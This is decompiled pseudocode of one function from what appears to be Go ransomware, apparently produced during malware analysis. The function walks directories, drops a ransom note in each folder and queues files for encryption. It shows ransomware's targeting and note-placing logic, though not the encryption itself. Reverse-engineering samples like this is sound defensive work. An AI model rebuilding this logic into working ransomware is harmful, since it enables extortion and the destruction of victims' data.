
/* WARNING: Unknown calling convention */
/* Name: main.(*EncryptionEngine).EncryptPath.func1.(*EncryptionEngine).walkAndQueue.1
   Start: 004db400
   End: 004db5c0 */

void main___EncryptionEngine__EncryptPath_func1___EncryptionEngine__walkAndQueue_1
               (undefined8 param_1,undefined8 param_2,int param_3,undefined8 param_4,int param_5,
               undefined8 param_6)

{
  main_EncryptionEngine *pmVar1;
  char extraout_AL;
  char cVar2;
  char extraout_AL_00;
  char extraout_AL_01;
  char extraout_AL_02;
  int unaff_RDX;
  int unaff_R14;
  undefined8 uStack0000000000000008;
  undefined8 uStack0000000000000010;
  int iStack0000000000000018;
  undefined8 uStack0000000000000020;
  int iStack0000000000000028;
  undefined8 uStack0000000000000030;
  undefined8 local_20;
  undefined8 local_18;
  sync_WaitGroup *local_10;
  
  uStack0000000000000008 = param_1;
  iStack0000000000000018 = param_3;
  uStack0000000000000010 = param_2;
  iStack0000000000000028 = param_5;
  uStack0000000000000020 = param_4;
  uStack0000000000000030 = param_6;
                    /* /root/victims/ransom/daf/enc.go:455 */
  while (&stack0x00000000 <= *(undefined1 **)(unaff_R14 + 0x10)) {
                    /* /root/victims/ransom/daf/enc.go:455 */
    runtime_morestack();
  }
                    /* /root/victims/ransom/daf/enc.go:456 */
  if (iStack0000000000000028 != 0) {
                    /* /root/victims/ransom/daf/enc.go:457 */
    return;
  }
                    /* /root/victims/ransom/daf/enc.go:455 */
  pmVar1 = *(main_EncryptionEngine **)(unaff_RDX + 8);
                    /* /root/victims/ransom/daf/enc.go:462 */
  runtime_selectnbrecv(0,pmVar1->stopChan);
  if (extraout_AL != '\0') {
                    /* /root/victims/ransom/daf/enc.go:463 */
    return;
  }
                    /* /root/victims/ransom/daf/enc.go:467 */
  cVar2 = (**(code **)(iStack0000000000000018 + 0x18))(uStack0000000000000020);
  if (cVar2 != '\0') {
                    /* /root/victims/ransom/daf/enc.go:469 */
    main___EncryptionEngine__shouldSkipDirectory
              (pmVar1,uStack0000000000000008,uStack0000000000000010);
    if (extraout_AL_00 != '\0') {
                    /* /root/victims/ransom/daf/enc.go:470 */
      return;
    }
                    /* /root/victims/ransom/daf/enc.go:473 */
    main___EncryptionEngine__placeRansomNote(pmVar1,uStack0000000000000008,uStack0000000000000010);
                    /* /root/victims/ransom/daf/enc.go:474 */
    return;
  }
                    /* /root/victims/ransom/daf/enc.go:478 */
  main___EncryptionEngine__shouldEncryptFile
            (pmVar1,uStack0000000000000008,uStack0000000000000010,iStack0000000000000018,
             uStack0000000000000020);
  if (extraout_AL_01 == '\0') {
                    /* /root/victims/ransom/daf/enc.go:488 */
    main___EncryptionEngine__recordSkipped(pmVar1);
  }
  else {
                    /* /root/victims/ransom/daf/enc.go:479 */
    local_10 = &pmVar1->fileWg;
    sync___WaitGroup__Add(local_10,1);
                    /* /root/victims/ransom/daf/enc.go:481 */
    local_20 = uStack0000000000000008;
    local_18 = uStack0000000000000010;
    runtime_selectnbsend(pmVar1->fileQueue,&local_20);
    if (extraout_AL_02 == '\0') {
                    /* /root/victims/ransom/daf/enc.go:484 */
      sync___WaitGroup__Done(local_10);
                    /* /root/victims/ransom/daf/enc.go:485 */
      main___EncryptionEngine__recordSkipped(pmVar1);
    }
  }
                    /* /root/victims/ransom/daf/enc.go:491 */
  return;
}

